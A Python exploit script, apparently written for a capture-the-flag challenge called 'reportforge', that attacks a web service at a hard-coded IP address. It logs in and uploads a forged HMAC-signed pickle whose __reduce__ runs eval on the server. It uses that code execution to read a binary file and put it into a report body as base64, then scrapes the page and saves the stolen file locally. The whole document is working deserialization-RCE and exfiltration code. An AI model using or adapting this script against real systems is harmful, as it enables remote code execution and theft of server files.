#!/usr/bin/env python3
"""Exfiltrate /usr/local/sbin/reportd binary (readable by analyst) as base64 report body."""
import subprocess, os, pickle, base64, hmac, hashlib, re, sys

B = "http://3.111.13.29:42735"
J = "/tmp/rfB.jar"
KEY = b"c8e1f4a29b7d6035a2e9b7d6c1f4a8e3d9c2f7a4e1b8d6035c2a9e7f4b1d60358"

def sh(args, out=None):
    cmd = ["curl", "-s", "-m", "60", "-b", J, "-c", J] + args
    if out:
        cmd += ["-o", out, "-w", "%{http_code}"]
    return subprocess.run(cmd, capture_output=True).stdout.decode(errors="replace").strip()

def payload(expr, path):
    class E:
        def __reduce__(self):
            return (eval, (expr,))
    raw = pickle.dumps(E())
    sig = hmac.new(KEY, raw, hashlib.sha256).hexdigest()
    open(path + ".bin", "wb").write((sig + "." + base64.b64encode(raw).decode()).encode())
    return path + ".bin"

if os.path.exists(J):
    os.unlink(J)
print("login:", sh(["-X", "POST", "-d", "username=zzA&password=zzA", f"{B}/login"], "/tmp/Bl"))

expr = ("{'title':'binb64','body':__import__('base64').b64encode(__import__('builtins').open('/var/spool/reportforge/rd.bin','rb').read()).decode(),'tags':''}")
print("import:", sh(["-X", "POST", "-F", f"backup=@{payload(expr,'/tmp/wB')}", f"{B}/report/import"], "/tmp/Bi"))
sh([f"{B}/"], "/tmp/Bd")
d = open("/tmp/Bd", "rb").read().decode("utf-8", "replace")
ids = re.findall(r'href="/report/(\d+)"', d)
rid = ids[0] if ids else None
print("rid", rid)
sh([f"{B}/report/{rid}"], "/tmp/Br")
h = open("/tmp/Br", "rb").read().decode("utf-8", "replace")
m = re.search(r'white-space:pre-wrap;">([A-Za-z0-9+/=]+)</div>', h)
if not m:
    print("NO B64", h[:300]); sys.exit(1)
raw = base64.b64decode(m.group(1))
open("/mnt/c/Users/Professional/Documents/MultiTool/HomeChats/Chat-94/ctf/reportforge/reportd.bin", "wb").write(raw)
print("saved", len(raw))
